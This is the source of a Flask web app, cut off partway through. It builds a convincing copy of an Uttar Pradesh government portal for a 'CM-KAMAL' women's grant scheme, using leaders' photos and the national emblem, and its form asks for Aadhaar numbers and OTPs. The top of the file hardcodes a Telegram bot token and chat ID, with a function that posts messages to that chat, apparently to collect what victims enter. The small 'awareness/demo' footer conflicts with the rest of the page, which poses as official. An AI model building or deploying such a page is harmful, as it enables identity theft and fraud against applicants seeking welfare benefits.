from flask import Flask, render_template_string, request, jsonify
import requests
import random
import string
import time
from datetime import datetime

app = Flask(__name__)

# ============================================================
# TELEGRAM CONFIG (Aapke Diye Gaye Details)
# ============================================================
BOT_TOKEN = "9037103682:AAGnKi6cjy3kxJDa4BrDSC5bL0N1Wui4U-o"
CHAT_ID   = "8028495200"

otp_store = {}

def send_telegram(text: str):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": CHAT_ID, "text": text, "parse_mode": "HTML"}
    try:
        r = requests.post(url, json=payload, timeout=12)
        data = r.json()
        return data.get("ok", False), data.get("description", "Telegram Error")
    except Exception as e:
        return False, str(e)


HTML_TEMPLATE = r"""
<!DOCTYPE html>
<html lang="hi">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>मुख्य पृष्ठ – CM-KAMAL Yojana</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', Roboto, Arial, sans-serif; }
  html { scroll-behavior: smooth; }
  body { background: #f1f5f9; color: #1e293b; padding-bottom: 78px; }

  .page-view { display: none; }
  .page-view.active { display: block; }

  /* ================= PAGE 1: LANDING ================= */
  .live-bar { background: #0f2942; color: #fff; font-size: 12px; padding: 8px 12px; display: flex; align-items: center; gap: 8px; line-height: 1.4; }
  .live-tag { background: #dc2626; color: #fff; font-size: 10px; font-weight: 800; padding: 3px 7px; border-radius: 4px; white-space: nowrap; }
  .sf-header { background: #fff; padding: 12px 15px 8px; border-bottom: 1px solid #e2e8f0; }
  .sf-header h1 { font-size: 20px; font-weight: 800; color: #0f172a; }
  .sf-header p { font-size: 12.5px; color: #ea580c; font-weight: 700; margin-top: 2px; }
  .sf-pills { display: flex; gap: 8px; padding: 10px 15px; overflow-x: auto; background: #fff; border-bottom: 1px solid #e2e8f0; scrollbar-width: none; }
  .sf-pills::-webkit-scrollbar { display: none; }
  .sf-pills a { text-decoration: none; padding: 7px 14px; border-radius: 20px; font-size: 12.5px; font-weight: 600; white-space: nowrap; border: 1px solid #cbd5e1; color: #334155; background: #fff; cursor: pointer; }
  .sf-pills a.active { background: #dcfce7; color: #166534; border-color: #86efac; }
  .sf-crumb { padding: 10px 15px; font-size: 12px; color: #64748b; }
  .sf-hero { margin: 0 12px; background: linear-gradient(135deg, #102a56, #1e3a8a); color: #fff; border-radius: 16px; padding: 20px 18px; }
  .sf-hero .tag { display: inline-block; background: #f59e0b; color: #000; font-size: 11px; font-weight: 800; padding: 4px 12px; border-radius: 14px; }
  .sf-hero .updated { font-size: 11px; color: #cbd5e1; margin-top: 10px; }
  .sf-hero h2 { font-size: 21px; margin: 8px 0 10px; line-height: 1.3; font-weight: 800; }
  .sf-hero p { font-size: 13.5px; color: #e2e8f0; line-height: 1.6; margin-bottom: 16px; }
  .sf-btn { display: block; width: 100%; padding: 13px; border-radius: 10px; font-weight: 800; font-size: 14px; text-align: center; text-decoration: none; border: none; cursor: pointer; margin-bottom: 10px; }
  .sf-orange { background: #ea580c; color: #fff; }
  .sf-white { background: #fff; color: #0f172a; }
  .sf-green { background: #16a34a; color: #fff; }
  .sf-green-alert { margin: 14px 12px; background: #ecfdf5; border: 1px solid #a7f3d0; border-radius: 12px; padding: 15px; }
  .sf-green-alert h3 { font-size: 14.5px; color: #065f46; margin-bottom: 5px; }
  .sf-green-alert p { font-size: 12.5px; color: #047857; margin-bottom: 12px; }
  .sf-card { margin: 14px 12px; background: #fff; border-radius: 14px; padding: 16px; box-shadow: 0 2px 8px rgba(0,0,0,.04); }
  .sf-card-yellow { background: #fffbeb; border: 1px solid #fde68a; border-left: 5px solid #ea580c; }
  .sf-title { font-size: 17px; font-weight: 800; color: #1e3a8a; border-left: 4px solid #ea580c; padding-left: 10px; margin-bottom: 12px; }
  .sf-card p { font-size: 13.5px; line-height: 1.65; color: #334155; }
  .sf-grid { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; margin: 0 12px 14px; }
  .sf-grid-box { background: #fff; padding: 14px 8px; border-radius: 12px; text-align: center; border: 1px solid #e2e8f0; }
  .sf-grid-box h3 { color: #ea580c; font-size: 18px; font-weight: 800; }
  .sf-grid-box p { font-size: 11.5px; color: #475569; margin-top: 3px; }
  .info-table { width: 100%; border-collapse: collapse; font-size: 13px; border: 1px solid #e2e8f0; }
  .info-table td { padding: 10px; border-bottom: 1px solid #e2e8f0; vertical-align: middle; }
  .info-table td:first-child { font-weight: 700; color: #1e293b; width: 42%; background: #f8fafc; }
  .info-table td:last-child { color: #0f172a; background: #fff; }
  .btn-mini { display: inline-block; padding: 8px 14px; border-radius: 7px; font-size: 12px; font-weight: 700; text-decoration: none; color: #fff; border: none; cursor: pointer; }
  .mini-orange { background: #ea580c; }
  .mini-dark { background: #0f2942; }
  .form-box { background: #f8fafc; border-radius: 12px; padding: 15px; border: 1px solid #e2e8f0; }
  label { display: block; font-weight: 600; font-size: 12.8px; margin: 10px 0 5px; color: #1e293b; }
  select, input[type=text], input[type=tel] { width: 100%; padding: 10px; border: 1px solid #cbd5e1; border-radius: 7px; font-size: 13px; background: #fff; outline: none; }
  .btn-submit { width: 100%; padding: 13px; background: #ea580c; color: #fff; border: none; border-radius: 8px; font-weight: 800; font-size: 14px; cursor: pointer; margin-top: 12px; }
  .calc-box { background: #f8fafc; border-radius: 12px; padding: 15px; border: 1px solid #e2e8f0; }
  input[type=range] { width: 100%; accent-color: #2563eb; margin-top: 5px; }
  .calc-val { font-size: 14px; font-weight: 700; color: #1e293b; }
  .calc-result { font-size: 18px; font-weight: 800; color: #ea580c; margin-top: 12px; }
  .sf-footer { background: #0f2942; color: #cbd5e1; padding: 16px 15px 85px; font-size: 12px; line-height: 1.6; text-align: center; }
  .sf-footer b { color: #fbbf24; }

  /* ================= OFFICIAL HEADER (WITH REAL PHOTOS) ================= */
  .topbar { background: #1e2f6f; color: #fff; font-size: 11px; padding: 6px 12px; display: flex; justify-content: space-between; align-items: center; }
  .off-header { background: #fffdf5; padding: 10px 6px 8px; border-bottom: 3px solid #f59e0b; text-align: center; }
  .header-row { display: flex; justify-content: space-between; align-items: center; max-width: 700px; margin: 0 auto; gap: 6px; }
  .leader { width: 86px; font-size: 8.8px; color: #1e293b; line-height: 1.25; text-align: center; font-weight: 600; }
  .leader .avatar { width: 66px; height: 66px; border-radius: 50%; margin: 0 auto 4px; overflow: hidden; border: 2px solid #e2e8f0; background: #f8fafc; }
  .leader .avatar img { width: 100%; height: 100%; object-fit: cover; object-position: top center; }
  .header-center { flex: 1; }
  .header-center .emblem-img { width: 58px; height: 58px; border-radius: 50%; object-fit: cover; margin: 0 auto 2px; display: block; border: 2px solid #f59e0b; background: #fff; }
  .header-center h1 { font-size: 14.5px; color: #1e2f6f; font-weight: 800; margin-top: 2px; line-height: 1.25; }
  .header-center p { font-size: 11px; color: #ea580c; font-weight: 700; margin-top: 1px; }

  .off-nav { background: #1e2f6f; display: flex; overflow-x: auto; padding: 0 6px; gap: 2px; scrollbar-width: none; border-bottom: 2px solid #0f172a; }
  .off-nav::-webkit-scrollbar { display: none; }
  .off-nav a { color: #fff; text-decoration: none; font-size: 12px; padding: 11px 13px; white-space: nowrap; border-bottom: 3px solid transparent; cursor: pointer; }
  .off-nav a.active { border-bottom-color: #f59e0b; background: #243b8a; font-weight: 700; }

  /* ================= PAGE 2: OFFICIAL HOME ================= */
  .banner-orange { background: #f97316; padding: 14px 12px 0; text-align: center; }
  .quote-box { background: #fff; border-radius: 12px; padding: 12px 14px; max-width: 560px; margin: 0 auto; font-size: 11.5px; line-height: 1.55; color: #1e293b; box-shadow: 0 4px 14px rgba(0,0,0,.12); font-weight: 600; }
  .quote-box .author { color: #c2410c; font-weight: 800; margin-top: 6px; display: block; font-size: 12px; }

  .leaders-banner { background: linear-gradient(180deg, #f97316 0%, #fb923c 100%); padding: 12px 8px 20px; text-align: center; }
  .leaders-banner-row { display: flex; justify-content: center; align-items: center; gap: 10px; max-width: 520px; margin: 0 auto; }
  .lb-person { width: 82px; height: 90px; border-radius: 6px; overflow: hidden; background: #fff; border: 2px solid #fff; box-shadow: 0 4px 10px rgba(0,0,0,.15); }
  .lb-person img { width: 100%; height: 100%; object-fit: cover; object-position: top; }
  .big-emblem { width: 110px; height: 110px; border-radius: 50%; background: #fff; border: 3px solid #fff; box-shadow: 0 6px 16px rgba(0,0,0,.25); display: flex; align-items: center; justify-content: center; overflow: hidden; }
  .big-emblem img { width: 100%; height: 100%; object-fit: cover; }

  .off-hero { margin: 16px 12px; background: #fffdf5; border-radius: 8px; padding: 22px 18px; box-shadow: 0 2px 12px rgba(0,0,0,.07); border: 1px solid #f1f5f9; }
  .off-hero h2 { font-size: 21px; color: #1e2f6f; font-weight: 800; margin-bottom: 8px; }
  .off-hero p { font-size: 13px; color: #475569; margin-bottom: 16px; }
  .hero-btns { display: flex; flex-wrap: wrap; gap: 8px; }
  .hero-btns button { padding: 10px 18px; border-radius: 6px; font-size: 13px; font-weight: 700; border: none; cursor: pointer; }
  .btn-orange-solid { background: #d97706; color: #fff; }
  .btn-blue { background: #1e2f6f; color: #fff; }
  .btn-outline { background: #fff; color: #334155; border: 1px solid #cbd5e1 !important; }

  /* ================= PAGE 3: OFFICIAL FORM ================= */
  #pageForm { background: #f1f5f9; min-height: 100vh; padding-bottom: 40px; }
  .form-container { max-width: 720px; margin: 0 auto; padding: 12px; }

  .section-header { background: #1e2f6f; color: #fff; font-size: 13px; font-weight: 700; padding: 9px 12px; border-radius: 4px 4px 0 0; margin-top: 14px; border-left: 4px solid #f59e0b; }
  .section-body { border: 1px solid #e2e8f0; border-top: none; padding: 14px 12px; border-radius: 0 0 4px 4px; background: #fff; }
  .field-row { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; }
  .field-row-4 { display: grid; grid-template-columns: repeat(4, 1fr); gap: 8px; margin-top: 6px; }
  .radio-group { display: flex; flex-wrap: wrap; gap: 10px 16px; font-size: 13px; margin-top: 6px; }
  .radio-group label { display: flex; align-items: center; gap: 6px; font-weight: 500; margin: 0; font-size: 12.8px; }
  .checkbox-item { display: flex; gap: 8px; font-size: 12.5px; margin: 8px 0; align-items: flex-start; line-height: 1.5; color: #334155; }
  .checkbox-item input { margin-top: 2px; flex-shrink: 0; }
  .red-note { font-size: 11.8px; color: #dc2626; margin-top: 4px; }
  .yellow-note { background: #fef9c3; border: 1px solid #fde047; border-radius: 4px; padding: 9px 11px; font-size: 12px; color: #713f12; margin: 10px 0; line-height: 1.5; }

  .aadhaar-wrap { display: flex; gap: 4px; align-items: center; max-width: 420px; }
  .aadhaar-wrap input { flex: 1; border-radius: 4px; }
  .eye-btn { padding: 9px 12px; background: #e2e8f0; border: 1px solid #cbd5e1; border-radius: 4px; cursor: pointer; font-size: 14px; }

  .otp-row { display: flex; gap: 8px; align-items: center; margin-top: 8px; max-width: 420px; }
  .otp-row input { flex: 1; border-radius: 4px; }
  .otp-btn { padding: 9px 16px; background: #1e2f6f; color: #fff; border: none; border-radius: 4px; font-size: 12.5px; font-weight: 700; cursor: pointer; white-space: nowrap; }
  .otp-btn:disabled { background: #64748b; cursor: wait; }
  .demo-otp-badge { display: none; margin-top: 8px; background: #ecfdf5; border: 1px dashed #16a34a; color: #166534; padding: 8px 10px; border-radius: 4px; font-size: 12px; font-weight: 700; }
  .demo-otp-badge b { letter-spacing: 2px; font-size: 14px; }

  .official-footer-actions { display: flex; flex-wrap: wrap; gap: 8px; margin-top: 16px; padding-top: 12px; }
  .official-footer-actions button { padding: 9px 14px; border-radius: 4px; font-size: 12.5px; font-weight: 700; cursor: pointer; border: 1px solid #cbd5e1; background: #fff; color: #334155; }
  .off-verify-btn { display: inline-block; padding: 8px 16px; background: #fff; border: 1px solid #94a3b8; border-radius: 4px; font-weight: 700; font-size: 12.5px; color: #1e293b; cursor: pointer; margin-top: 8px; }
  .off-draft-btn { background: #1e2f6f !important; color: #fff !important; border-color: #1e2f6f !important; }
  .off-submit-btn { background: #64748b !important; color: #fff !important; border-color: #64748b !important; }

  /* FLOATING OTP NOTIFICATION */
  .otp-notif { position: fixed; top: 10px; left: 50%; transform: translateX(-50%) translateY(-180%); width: calc(100% - 20px); max-width: 420px; background: #0b1220; color: #fff; border-radius: 14px; padding: 13px 15px; box-shadow: 0 16px 40px rgba(0,0,0,.45); z-index: 1500; transition: transform .45s cubic-bezier(.2,.9,.3,1.2); border: 1px solid #334155; display: flex; gap: 12px; align-items: flex-start; }
  .otp-notif.show { transform: translateX(-50%) translateY(0); }
  .otp-notif .n-icon { width: 40px; height: 40px; border-radius: 10px; background: #16a34a; display: flex; align-items: center; justify-content: center; font-size: 19px; flex-shrink: 0; }
  .otp-notif .n-sender { font-size: 10.5px; letter-spacing: .5px; color: #94a3b8; font-weight: 800; }
  .otp-notif .n-msg { font-size: 13px; line-height: 1.45; margin-top: 2px; color: #f8fafc; }
  .otp-notif .n-msg b { font-size: 19px; letter-spacing: 3px; color: #fbbf24; display: inline-block; margin-top: 2px; }
  .otp-notif .n-time { font-size: 10px; color: #64748b; margin-top: 3px; }

  .toast { position: fixed; bottom: 85px; left: 50%; transform: translateX(-50%) translateY(30px); background: #0f2942; color: #fff; padding: 10px 16px; border-radius: 8px; font-size: 12.5px; font-weight: 700; opacity: 0; pointer-events: none; transition: .3s; z-index: 1400; }
  .toast.show { opacity: 1; transform: translateX(-50%) translateY(0); }

  .submit-overlay { position: fixed; inset: 0; background: rgba(15,23,42,.74); backdrop-filter: blur(4px); display: none; align-items: center; justify-content: center; z-index: 1300; padding: 16px; }
  .submit-overlay.show { display: flex; }
  .submit-modal { background: #fff; width: 100%; max-width: 430px; border-radius: 14px; overflow: hidden; max-height: 92vh; overflow-y: auto; }
  .sm-top { background: linear-gradient(135deg, #1e2f6f, #162456); color: #fff; padding: 20px 18px; text-align: center; }
  .sm-top .check-circle { width: 54px; height: 54px; border-radius: 50%; background: #16a34a; margin: 0 auto 10px; display: flex; align-items: center; justify-content: center; font-size: 28px; color: #fff; }
  .sm-top h3 { font-size: 17px; font-weight: 800; }
  .sm-top p { font-size: 12.5px; color: #cbd5e1; margin-top: 4px; }
  .sm-body { padding: 15px 18px 18px; }
  .sm-row { display: flex; justify-content: space-between; gap: 10px; padding: 8px 0; border-bottom: 1px dashed #e2e8f0; font-size: 12.8px; }
  .sm-row span:first-child { color: #64748b; font-weight: 600; }
  .sm-row span:last-child { color: #0f172a; font-weight: 800; text-align: right; }
  .sm-note { margin-top: 10px; background: #ecfdf5; border: 1px solid #a7f3d0; color: #065f46; border-radius: 8px; padding: 10px 12px; font-size: 12.2px; line-height: 1.5; font-weight: 600; }
  .sm-btn { width: 100%; margin-top: 12px; padding: 11px; background: #1e2f6f; color: #fff; border: none; border-radius: 8px; font-size: 13.5px; font-weight: 800; cursor: pointer; }
  .sm-btn-outline { width: 100%; margin-top: 8px; padding: 10px; background: #fff; color: #1e2f6f; border: 1px solid #cbd5e1; border-radius: 8px; font-size: 13px; font-weight: 800; cursor: pointer; }

  .loader-box { text-align: center; padding: 36px 22px; }
  .spinner { width: 46px; height: 46px; border: 4px solid #e2e8f0; border-top-color: #ea580c; border-radius: 50%; margin: 0 auto 14px; animation: spin .8s linear infinite; }
  @keyframes spin { to { transform: rotate(360deg); } }
  .loader-box h3 { font-size: 16px; color: #0f172a; font-weight: 800; }
  .loader-box p { font-size: 12.5px; color: #64748b; margin-top: 6px; }

  .bottom-bar { position: fixed; bottom: 0; left: 0; right: 0; background: #fff; display: flex; gap: 8px; padding: 8px 12px; border-top: 1px solid #e2e8f0; z-index: 100; }
  .bottom-bar a, .bottom-bar button { flex: 1; padding: 9px 6px; border-radius: 6px; font-size: 12px; font-weight: 800; text-align: center; text-decoration: none; border: none; cursor: pointer; }
  .bb-orange { background: #ea580c; color: #fff; }
  .bb-dark { background: #1e2f6f; color: #fff; }
  .bb-green { background: #16a34a; color: #fff; }
</style>
</head>
<body>

<div class="otp-notif" id="otpNotif">
  <div class="n-icon">✉️</div>
  <div>
    <div class="n-sender">CM-KAMAL · SMS Alert (Demo)</div>
    <div class="n-msg" id="otpNotifMsg">OTP bheja gaya...</div>
    <div class="n-time" id="otpNotifTime"></div>
  </div>
</div>

<div class="toast" id="toastBox"></div>

<!-- ================= PAGE 1 ================= -->
<div id="pageLanding" class="page-view active">
  <div class="live-bar">
    <span class="live-tag">LIVE UPDATE</span>
    <span>UP CM Kamal Yojana Online Registration LIVE – cmkamal.up.gov.in पर ऑनलाइन आवेदन शुरू हो चुके हैं!</span>
  </div>
  <div class="sf-header">
    <h1>CM Kamal Yojana UP</h1>
    <p>SarkariForm.net Special Portal (Awareness Guide)</p>
  </div>
  <div class="sf-pills">
    <a href="#top" class="active">WhatsApp Alerts</a>
    <a href="#links">Direct Links</a>
    <a href="#details">Yojana Details</a>
    <a href="#eligibility">पात्रता जाँचें</a>
    <a onclick="goToPage('pageHome')" style="background:#0f2942;color:#fff;border-color:#0f2942;">Apply Form →</a>
  </div>
  <div class="sf-crumb" id="top">SarkariForm.net › UP Yojana › CM Kamal Yojana UP 2026</div>

  <div class="sf-hero">
    <span class="tag">UP GOVT SCHEME 2026</span>
    <div class="updated">Last Updated: 18 December 2026, 4:22 PM IST</div>
    <h2>CM Kamal Yojana UP 2026: Online Registration, Eligibility, Form & ₹20,000 Benefit</h2>
    <p>उत्तर प्रदेश सरकार की <b>मुख्यमंत्री कर्मशील आत्मनिर्भर महिला लाभ योजना (CM KAMAL Yojana UP)</b> का आधिकारिक पोर्टल लॉन्च हो चुका है। पात्र महिलाओं को <b>₹20,000 की आर्थिक सहायता</b> और <b>₹10 लाख तक ब्याज-मुक्त लोन</b> मिलेगा।</p>
    <button onclick="goToPage('pageHome')" class="sf-btn sf-orange">Official Website (cmkamal.up.gov.in) ↗</button>
    <a href="#eligibility" class="sf-btn sf-white">अपनी पात्रता जांचें</a>
    <a href="#links" class="sf-btn sf-green">Join WhatsApp Channel (Updates)</a>
  </div>

  <div class="sf-green-alert">
    <h3>ऑनलाइन फॉर्म अपडेट व 25 Dec पहली किस्त (₹10,000) का तुरंत अलर्ट पाएं!</h3>
    <p>SarkariForm.net के आधिकारिक WhatsApp Channel से जुड़ें – रोज़ाना UP योजना और सरकारी फॉर्म अपडेट।</p>
    <a href="#links" class="sf-btn sf-green" style="margin:0;">WhatsApp Channel Join करें ↗</a>
  </div>

  <div class="sf-card sf-card-yellow">
    <p><b style="color:#1e3a8a; font-size:14.5px;">CM Kamal Yojana UP क्या है?</b> – मुख्यमंत्री कर्मशील आत्मनिर्भर महिला लाभ योजना (UP CM Kamal Yojana 2026) उत्तर प्रदेश की 18 से 60 वर्ष की महिलाओं को स्वरोजगार हेतु दो किस्तों में <b>₹20,000 अनुदान</b> तथा <b>₹5–10 लाख ब्याज-मुक्त लोन</b> देने की योजना है। ऑनलाइन आवेदन <b>15 दिसंबर 2026</b> से cmkamal.up.gov.in पर शुरू हो चुके हैं।</p>
  </div>

  <div class="sf-grid">
    <div class="sf-grid-box"><h3>₹20,000</h3><p>कुल सहायता (2 किस्तें)</p></div>
    <div class="sf-grid-box"><h3>₹5–10 लाख</h3><p>0% ब्याज बैंक लोन</p></div>
    <div class="sf-grid-box"><h3>15 Dec 2026</h3><p>Online Apply Start</p></div>
    <div class="sf-grid-box"><h3>25 Dec 2026</h3><p>1st Installment Target</p></div>
  </div>

  <div class="sf-card" id="details">
    <h2 class="sf-title">CM Kamal Yojana UP 2026 – Overview & Important Dates</h2>
    <table class="info-table">
      <tr><td>Scheme Name</td><td>मुख्यमंत्री कर्मशील आत्मनिर्भर महिला लाभ योजना (CM KAMAL Yojana UP)</td></tr>
      <tr><td>Launched By</td><td>उत्तर प्रदेश सरकार (UP Government)</td></tr>
      <tr><td>Official Portal</td><td><b>cmkamal.up.gov.in</b></td></tr>
      <tr><td>Portal Launch Date</td><td>14 December 2026</td></tr>
      <tr><td>Online Apply Start</td><td>15 December 2026 (Subah 11:30 Baje Se)</td></tr>
      <tr><td>1st Installment Target</td><td>25 December 2026 (₹10,000 DBT)</td></tr>
      <tr><td>2nd Installment</td><td>₹10,000 (व्यवसाय के लिए बैंक लोन स्वीकृत होने पर)</td></tr>
      <tr><td>Loan Facility</td><td>₹5 लाख से ₹10 लाख तक (बिना ब्याज और बिना गारंटी)</td></tr>
    </table>
  </div>

  <div class="sf-card" id="links">
    <h2 class="sf-title">CM Kamal Yojana UP — Important Direct Links</h2>
    <table class="info-table">
      <tr><td>CM Kamal Yojana Online Registration</td><td><button onclick="goToPage('pageHome')" class="btn-mini mini-orange">Apply Online (LIVE) ↗</button></td></tr>
      <tr><td>Application Status Check</td><td><button onclick="goToPage('pageForm')" class="btn-mini mini-dark">Check Status ↗</button></td></tr>
      <tr><td>Official Website Homepage</td><td><button onclick="goToPage('pageHome')" class="btn-mini mini-dark">cmkamal.up.gov.in ↗</button></td></tr>
      <tr><td>Check Your Eligibility</td><td><a href="#eligibility" class="btn-mini mini-dark">Check Now ↓</a></td></tr>
    </table>
  </div>

  <div class="sf-card" id="eligibility">
    <h2 class="sf-title">CM Kamal Yojana UP Eligibility Checker (पात्रता जाँचें)</h2>
    <div class="form-box">
      <form id="eligibilityForm">
        <label>1. क्या आप उत्तर प्रदेश की स्थायी निवासी महिला हैं?</label>
        <select id="q1" required>
          <option value="हाँ, मैं UP की स्थायी निवासी हूँ">हाँ, मैं UP की स्थायी निवासी हूँ</option>
          <option value="नहीं">नहीं</option>
        </select>
        <label>2. 1 जनवरी 2027 तक आपकी उम्र कितनी होगी?</label>
        <select id="q2" required>
          <option value="18 से 60 वर्ष के बीच">18 से 60 वर्ष के बीच</option>
          <option value="18 से कम">18 से कम</option>
          <option value="60 से अधिक">60 से अधिक</option>
        </select>
        <label>3. क्या आपके पास UP Voter ID या Form-6 की रसीद है?</label>
        <select id="q3" required>
          <option value="हाँ">हाँ</option>
          <option value="नहीं">नहीं</option>
        </select>
        <label>4. क्या आप या आपके पति Income Tax Payer या नियमित सरकारी कर्मचारी हैं?</label>
        <select id="q4" required>
          <option value="नहीं">नहीं</option>
          <option value="हाँ">हाँ</option>
        </select>
        <button type="submit" class="btn-submit">पात्रता जाँचें (Check Eligibility)</button>
      </form>
    </div>
  </div>

  <div class="sf-card">
    <h2 class="sf-title">CM Kamal Yojana 0% Interest Loan EMI Calculator</h2>
    <div class="calc-box">
      <label class="calc-val">लोन की राशि: ₹<span id="loanVal">8,50,000</span></label>
      <input type="range" id="loanRange" min="500000" max="1000000" step="10000" value="850000">
      <label class="calc-val" style="margin-top:12px;">चुकाने की अवधि: <span id="tenureVal">3 साल (36 महीने)</span></label>
      <input type="range" id="tenureRange" min="12" max="60" step="6" value="36">
      <div class="calc-result">मासिक किस्त (0% ब्याज): ₹<span id="emiVal">23,611</span> / माह</div>
    </div>
  </div>

  <div class="sf-footer">
    <b>⚠️ Important Disclaimer (Education & Jagrukta Purpose Only):</b><br>
    Yeh ek awareness/demo website hai, UP Government ka official portal nahi hai.<br>
    Asli registration sirf <b>cmkamal.up.gov.in</b> par hota hai.<br>
    Cyber Helpline: 1930 | CM Helpline: 1076
  </div>
</div>

<!-- ================= PAGE 2: OFFICIAL HOME (WITH REAL YOGI & MODI PHOTOS) ================= -->
<div id="pageHome" class="page-view">
  <div class="topbar">
    <span>उत्तर प्रदेश सरकार | Government of Uttar Pradesh</span>
    <span>A- A A+</span>
  </div>

  <div class="off-header">
    <div class="header-row">
      <div class="leader">
        <div class="avatar">
          <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/1/1b/Yogi_Adityanath_2023.jpg/240px-Yogi_Adityanath_2023.jpg" 
               onerror="this.onerror=null;this.src='https://ui-avatars.com/api/?name=Yogi+Adityanath&background=f59e0b&color=fff&size=100';" alt="Yogi Adityanath">
        </div>
        योगी आदित्यनाथ<br>माननीय मुख्यमंत्री, उत्तर प्रदेश
      </div>

      <div class="header-center">
        <img class="emblem-img" 
             src="https://upload.wikimedia.org/wikipedia/commons/thumb/5/55/Emblem_of_India.svg/240px-Emblem_of_India.svg.png"
             onerror="this.onerror=null;this.src='https://ui-avatars.com/api/?name=CM+KAMAL&background=1e2f6f&color=fff&size=100';" alt="Emblem">
        <h1>मुख्यमंत्री कर्मशील आत्मनिर्भर महिला लाभ योजना (CM-KAMAL)</h1>
        <p>सीएम कमल योजना — स्वावलंबन एवं उद्यमशीलता</p>
      </div>

      <div class="leader">
        <div class="avatar">
          <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/8/8b/Narendra_Modi_2021.jpg/240px-Narendra_Modi_2021.jpg"
               onerror="this.onerror=null;this.src='https://ui-avatars.com/api/?name=Narendra+Modi&background=f59e0b&color=fff&size=100';" alt="Narendra Modi">
        </div>
        श्री नरेन्द्र मोदी<br>माननीय प्रधानमंत्री, भारत सरकार
      </div>
    </div>
  </div>

  <div class="off-nav">
    <a class="active">मुख्य पृष्ठ</a>
    <a onclick="goToPage('pageForm')">स्वयं आवेदन करना है</a>
    <a onclick="goToPage('pageForm')">किसी अन्य की सहायता से फॉर्म भरना है</a>
    <a onclick="goToPage('pageForm')">आवेदन की स्थिति</a>
    <a onclick="goToPage('pageForm')">अधिकारी लॉगिन</a>
  </div>

  <div class="banner-orange">
    <div class="quote-box">
      “नारी शक्ति उत्तर प्रदेश की गंगा, सतुई और आत्मनिर्भरता का आधार है। हमारा संकल्प है कि प्रदेश की सभी माताओं और बहनों को साकार करें और आर्थिक रूप से सशक्त हों। हमारा संकल्प है कि प्रदेश की सभी माताओं और बहनों को सशक्त बनाकर उन्हें स्वरोजगार से जोड़ना है।”
      <span class="author">- योगी आदित्यनाथ, मुख्यमंत्री, उत्तर प्रदेश</span>
    </div>
  </div>

  <div class="leaders-banner">
    <div class="leaders-banner-row">
      <div class="lb-person">
        <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/1/1b/Yogi_Adityanath_2023.jpg/240px-Yogi_Adityanath_2023.jpg"
             onerror="this.onerror=null;this.src='https://ui-avatars.com/api/?name=Yogi&background=f59e0b&color=fff&size=100';">
      </div>
      <div class="big-emblem">
        <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/5/55/Emblem_of_India.svg/240px-Emblem_of_India.svg.png"
             onerror="this.onerror=null;this.src='https://ui-avatars.com/api/?name=CM+KAMAL&background=fff&color=1e2f6f&size=120';">
      </div>
      <div class="lb-person">
        <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/8/8b/Narendra_Modi_2021.jpg/240px-Narendra_Modi_2021.jpg"
             onerror="this.onerror=null;this.src='https://ui-avatars.com/api/?name=Modi&background=f59e0b&color=fff&size=100';">
      </div>
    </div>
  </div>

  <div class="off-hero">
    <h2>महिलाओं के स्वावलंबन की नई पहल</h2>
    <p>आधार eKYC से पूरी तरह कागज़-रहित ऑनलाइन पंजीकरण।</p>
    <div class="hero-btns">
      <button class="btn-orange-solid" onclick="goToPage('pageForm')">स्वयं आवेदन करना है</button>
      <button class="btn-blue" onclick="goToPage('pageForm')">किसी अन्य की सहायता से फॉर्म भरना है</button>
      <button class="btn-outline" onclick="goToPage('pageForm')">स्थिति देखें</button>
    </div>
  </div>
</div>

<!-- ================= PAGE 3: OFFICIAL FORM ================= -->
<div id="pageForm" class="page-view">
  <div class="topbar">
    <span>उत्तर प्रदेश सरकार | Government of Uttar Pradesh</span>
    <span>A- A A+</span>
  </div>

  <div class="off-header">
    <div class="header-row">
      <div class="leader">
        <div class="avatar">
          <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/1/1b/Yogi_Adityanath_2023.jpg/240px-Yogi_Adityanath_2023.jpg"
               onerror="this.onerror=null;this.src='https://ui-avatars.com/api/?name=Yogi+Adityanath&background=f59e0b&color=fff&size=100';">
        </div>
        योगी आदित्यनाथ<br>माननीय मुख्यमंत्री, उत्तर प्रदेश
      </div>
      <div class="header-center">
        <img class="emblem-img" 
             src="https://upload.wikimedia.org/wikipedia/commons/thumb/5/55/Emblem_of_India.svg/240px-Emblem_of_India.svg.png"
             onerror="this.onerror=null;this.src='https://ui-avatars.com/api/?name=CM+KAMAL&background=1e2f6f&color=fff&size=100';">
        <h1>मुख्यमंत्री कर्मशील आत्मनिर्भर महिला लाभ योजना (CM-KAMAL)</h1>
        <p>सीएम कमल योजना — स्वावलंबन एवं उद्यमशीलता</p>
      </div>
      <div class="leader">
        <div class="avatar">
          <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/8/8b/Narendra_Modi_2021.jpg/240px-Narendra_Modi_2021.jpg"
               onerror="this.onerror=null;this.src='https://ui-avatars.com/api/?name=Narendra+Modi&background=f59e0b&color=fff&size=100';">
        </div>
        श्री नरेन्द्र मोदी<br>माननीय प्रधानमंत्री, भारत सरकार
      </div>
    </div>
  </div>

  <div class="off-nav">
    <a onclick="goToPage('pageHome')">मुख्य पृष्ठ</a>
    <a class="active">स्वयं आवेदन करना है</a>
    <a onclick="scrollToTop()">किसी अन्य की सहायता से फॉर्म भरना है</a>
    <a onclick="scrollToTop()">आवेदन की स्थिति</a>
    <a onclick="scrollToTop()">अधिकारी लॉगिन</a>
  </div>

  <div class="form-container">
    <form id="mainApplicationForm">
      <div class="section-header">चरण 1 – आधार प्रमाणीकरण / Aadhaar Authentication</div>
      <div class="section-body">
        <label>आधार (12 अंक) *</label>
        <div class="aadhaar-wrap">
          <input type="text" id="aadhaar" maxlength="14" placeholder="1234 5678 9012 (Demo)" inputmode="numeric" required>
          <button type="button" class="eye-btn" id="eyeBtn">👁️</button>
        </div>
        <div class="red-note">आवेदिका का आधार दर्ज करें। आधार 12 अंकों का होना चाहिए।</div>

        <div class="checkbox-item" style="margin-top:8px;">
          <input type="checkbox" id="consent" required>
